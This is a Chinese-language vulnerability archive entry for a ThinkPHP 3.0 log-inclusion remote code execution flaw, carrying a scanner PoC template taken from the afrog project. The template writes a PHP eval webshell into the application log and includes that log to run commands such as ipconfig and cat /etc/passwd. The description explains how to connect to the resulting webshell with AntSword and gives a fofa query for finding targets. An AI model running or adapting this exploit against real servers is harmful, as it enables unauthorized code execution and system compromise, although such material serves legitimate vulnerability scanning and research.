---
title: 'thinkphp-3-0-log-rce: Thinkphp 3.0 log 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Thinkphp 3.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-3-0-log-rce.yaml
biupoc_url: https://poc.biu.life/ti/lWioy-fMjLyYeENsTw5tTsqSHa02epbDeG1lwkfcr5uSLo76MaA1_ci_dLEx72MXTxVqo2X87tFyok9zIuaD0FQM_t5NTEBX5LbNZOOmz2bgFF4
references:
- https://www.cnblogs.com/Litsasuk/articles/18393333
- https://blog.csdn.net/qq_45925514/article/details/125126772
- https://drunkmars.top/2021/04/14/thinkphp%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90%E5%92%8C%E6%80%BB%E7%BB%93/
- https://www.modb.pro/db/501435
- https://pplsec.github.io/2019/02/17/ThinkPHP%E5%85%B8%E5%9E%8B%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%9320190111/
- https://github.com/Zero094/Vulnerability-verification
- https://www.ddosi.org/b215/
---

# thinkphp-3-0-log-rce: Thinkphp 3.0 log 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lWioy-fMjLyYeENsTw5tTsqSHa02epbDeG1lwkfcr5uSLo76MaA1_ci_dLEx72MXTxVqo2X87tFyok9zIuaD0FQM_t5NTEBX5LbNZOOmz2bgFF4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Thinkphp 3.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP是一套开源的、基于PHP的轻量级Web应用开发框架。该漏洞是在受影响的版本中，业务代码中如果模板赋值方法assign的第一个参数可控，则可导致模板文件路径变量被覆盖为携带攻击代码的文件路径，造成任意文件包含，执行任意代码。蚁剑连接，得到一个webshell，密码为1（日志文件名需改为今天的日期）debug模式关闭：http://x.x.x.x:23707/index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Common/22_04_13.logdebug模式开启：http://x.x.x.x:23707/index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Home/22_04_13.logfofa-query: "thinkphp"

## PoC

```yaml
id: thinkphp-3-0-log-rce

info:
  name: Thinkphp 3.0 log 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: false
  description: |
         ThinkPHP是一套开源的、基于PHP的轻量级Web应用开发框架。该漏洞是在受影响的版本中，业务代码中如果模板赋值方法assign的第一个参数可控，则可导致模板文件路径变量被覆盖为携带攻击代码的文件路径，造成任意文件包含，执行任意代码。
         蚁剑连接，得到一个webshell，密码为1（日志文件名需改为今天的日期）
         debug模式关闭：http://x.x.x.x:23707/index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Common/22_04_13.log
         debug模式开启：http://x.x.x.x:23707/index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Home/22_04_13.log
         fofa-query: "thinkphp"
  reference:
    - https://mp.weixin.qq.com/s/yuaJfZwr4ksstsW8nENoNA
    
set:
  logfilename: shortyear(0) + "_" + month(0) + "_" + day(0) + ".log"
rules:
  r0:
    request:
      method: GET
      path: /index.php?m=1
    expression: response.status == 404 && response.body.bcontains(b'ThinkPHP</a><sup>3.2.3</sup>')
  r1:
    request:
      method: GET
      path: /index.php?m=--><?=${@print(eval($_POST[1]))}?>
      headers:
        Cookie: PHPSESSID=t6drgq5cgde4caprfqv30joda0
        DNT: 1
    expression: response.status == 404 && response.body.bcontains(b'系统发生错误')  && response.headers["content-type"].contains("text/html")
  r2:
    request:
      method: POST
      path: /index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Common/{{logfilename}}
      body: "1=ipconfig"
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
  r3:
    request:
      method: POST
      path: /index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Home/{{logfilename}}
      body: "1=ipconfig"
    expression: response.status == 200 && response.body.bcontains(b'Windows IP')
  r22:
      request:
        method: POST
        path: /index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Common/{{logfilename}}
        body: "1=cat+/etc/passwd"
      expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r33:
    request:
      method: POST
      path: /index.php?m=Home&c=Index&a=index&value[_filename]=./Application/Runtime/Logs/Home/{{logfilename}}
      body: "1=cat+/etc/passwd"
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: (r0() && r1() && r2()) || (r0() && r1() && r3()) || (r0() && r1() && r22()) || (r0() && r1() && r33())
```

独立文件：[`pocs/2025/2025_thinkphp-3-0-log-rce-thinkphp-3-0-log-远程命令执行漏洞.yaml`](../../pocs/2025/2025_thinkphp-3-0-log-rce-thinkphp-3-0-log-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-3-0-log-rce.yaml
- https://www.cnblogs.com/Litsasuk/articles/18393333
- https://blog.csdn.net/qq_45925514/article/details/125126772
- https://drunkmars.top/2021/04/14/thinkphp%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90%E5%92%8C%E6%80%BB%E7%BB%93/
- https://www.modb.pro/db/501435
- https://pplsec.github.io/2019/02/17/ThinkPHP%E5%85%B8%E5%9E%8B%E6%BC%8F%E6%B4%9E%E6%80%BB%E7%BB%9320190111/
- https://github.com/Zero094/Vulnerability-verification
- https://www.ddosi.org/b215/
